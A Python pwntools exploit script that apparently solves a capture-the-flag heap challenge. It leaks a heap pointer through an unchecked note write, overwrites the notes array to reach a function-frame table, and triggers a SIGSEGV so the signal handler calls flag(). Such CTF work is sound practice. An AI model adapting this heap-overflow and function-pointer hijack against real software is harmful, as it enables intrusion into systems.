#!/usr/bin/env python3
from pwn import *
from pwnlib.util.packing import p64

exe = ELF('./ctf')
context.binary = exe
context.log_level = "info"
context.terminal = ["tmux", "splitw", "-h"]


def start(argv=[], *a, **kw):
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        return remote('127.0.0.1', 5000)
    else:
        return process([exe.path] + argv, *a, **kw)


gdbscript = '''
    break *read_note+92
    break *write_note+174
    c
    heap chunks
'''


def send_cmd(io, cmd: bytes, prompt: bytes = b"Give me your command:\n") -> bytes:
    """Send raw bytes or a command to stdin and return output up to the next prompt."""
    io.sendline(cmd)
    try:
        raw = io.recvuntil(prompt)
    except Exception:
        partial = io.clean(timeout=0.1)
        status = io.poll(block=True)
        print(f"[!] EOFError after sending {cmd!r} (exit status: {status})")
        print(f"[!] Partial output before exit: {partial!r}")
        raise

    if raw.endswith(prompt):
        return raw[: -len(prompt)].strip(b"\r\n")
    return raw.strip(b"\r\n")


def send_batch(io, commands, prompt: bytes = b"Give me your command:\n"):
    results = []
    for cmd in commands:
        results.append(send_cmd(io, cmd, prompt=prompt))
    return results


# ---------------------------------------------------------------------------
# Heap layout (deterministic offsets from the heap base):
#
#   +0x290  my_function_frames  (8 frames * 16 bytes)
#     +0x2a0  frame[0].name = "flag\0"     +0x2a8  frame[0].fp = flag
#     +0x2b0  frame[1].name = "exit\0"     +0x2b8  frame[1].fp = exit
#   +0x320  note 0  (8-byte allocation) -> user at +0x330
#   +0x360  note 1  (8-byte allocation)
#   +0x3a0  stdin stdio buffer (0x1010)
#   +0x13b0 note 2  (1200-byte allocation) -> user at +0x13c0
#   +0x1870 note 3  (1200-byte allocation)
#   +0x1d30 notes[] pointer array -> user at +0x1d40
#
# Ideas:
#  * write_note() does memcpy(notes[index] + offset, buffer, size) with no
#    bounds check -> arbitrary heap overflow.
#  * Overflowing note 0 (user +0x330) reaches the old/freed notes array; its
#    leftover slot still holds notes[2]'s pointer, leaked by read_note(0).
#  * The SIGSEGV handler calls frame[i].function_pointer(-1) whenever
#    frame[i].name == "exit". frame[0] already has .fp == flag, so renaming
#    frame[0] from "flag" to "exit" is enough.
#  * Redirect notes[0] to frame[0].name by overwriting the notes array entry
#    (heap+0x1d40) through note 2 at offset (0x1d40 - 0x13c0) = 0x980, then
#    write "exit" and force a SIGSEGV.
# ---------------------------------------------------------------------------

FRAME0_NAME = 0x2a0
NOTE2 = 0x13c0
NOTES_ARRAY = 0x1d40
NOTE2_TO_NOTES_ARRAY = NOTES_ARRAY - NOTE2  # 0x980


def attempt():
    io = start()
    prompt = b"Give me your command:\n"
    io.recvuntil(prompt, timeout=5)

    # 1) Create two 1200-byte notes (indices 2 and 3), overflow note 0,
    #    then read note 0 to leak notes[2]'s heap pointer.
    cmds = [
        b"C1200",
        b"C1200",
        b"W0 6 34" + b"A" * 34,
        b"R0",
    ]
    out = send_batch(io, cmds, prompt=prompt)
    r0 = out[-1]

    marker = b"Note at 0: "
    idx = r0.find(marker)
    if idx < 0:
        log.failure(f"Leak failed, output: {r0!r}")
        io.close()
        return False
    content = r0[idx + len(marker):]
    # printf adds a trailing newline; strip exactly one so the last 6 bytes
    # are the leaked pointer, not pointer + newline.
    if content.endswith(b"\n"):
        content = content[:-1]
    if len(content) < 6:
        log.failure("Leak too short")
        io.close()
        return False

    last6 = content[-6:]
    leaked = u64(last6.ljust(8, b"\x00"))
    log.info(f"Leaked note2 pointer: {hex(leaked)}")

    # Sanity check: note 2's user data sits at heap base + 0x13c0, so its low
    # 12 bits must be 0x3c0. Otherwise the leak was truncated (NUL in data).
    if (leaked & 0xfff) != 0x3c0:
        log.warning(f"Unexpected leak {hex(leaked)}, retrying")
        io.close()
        return False

    heap_base = leaked - NOTE2
    frame0_name = heap_base + FRAME0_NAME
    log.info(f"Heap base: {hex(heap_base)}")
    log.info(f"frame[0].name target: {hex(frame0_name)}")

    # 2) Redirect notes[0] -> frame[0].name via unchecked offset write from
    #    note 2 over the notes array entry (notes[0] is the first 8 bytes).
    ptr6 = p64(frame0_name)[:6]  # top 2 bytes are already NUL in the array
    if any(b in (0x00, 0x0a) for b in ptr6):
        log.warning(f"Pointer contains NUL/newline: {ptr6.hex()}, retrying")
        io.close()
        return False

    off = heap_base + NOTES_ARRAY - leaked
    assert off == NOTE2_TO_NOTES_ARRAY, hex(off)

    send_cmd(io, b"W2 %d 6" % off + ptr6, prompt=prompt)

    # 3) notes[0] now points at frame[0].name ("flag\0"). Overwrite the first
    #    4 bytes with "exit"; the existing NUL at offset 4 terminates it.
    send_cmd(io, b"W0 0 4exit", prompt=prompt)

    # Optional sanity check
    check = send_cmd(io, b"R0", prompt=prompt)
    log.info(f"R0 after overwrite: {check!r}")

    # 4) Force a SIGSEGV with an out-of-bounds write offset. handler() finds
    #    frame[0].name == "exit" and calls frame[0].function_pointer(-1),
    #    which is flag(-1).
    io.sendline(b"W0 2147483647 1A")

    try:
        final = io.recvrepeat(timeout=5)
    except EOFError:
        final = b""

    log.info(f"Final output: {final!r}")

    if b"FLAG" in final:
        log.success("flag() invoked! (Remote will print /home/user/flag.txt here)")
        io.close()
        return True

    log.failure("flag() was not invoked")
    io.close()
    return False


def main():
    for i in range(20):
        log.info(f"Attempt {i + 1}")
        try:
            if attempt():
                return
        except Exception as e:
            log.warning(f"Attempt failed with: {e}")


if __name__ == "__main__":
    main()
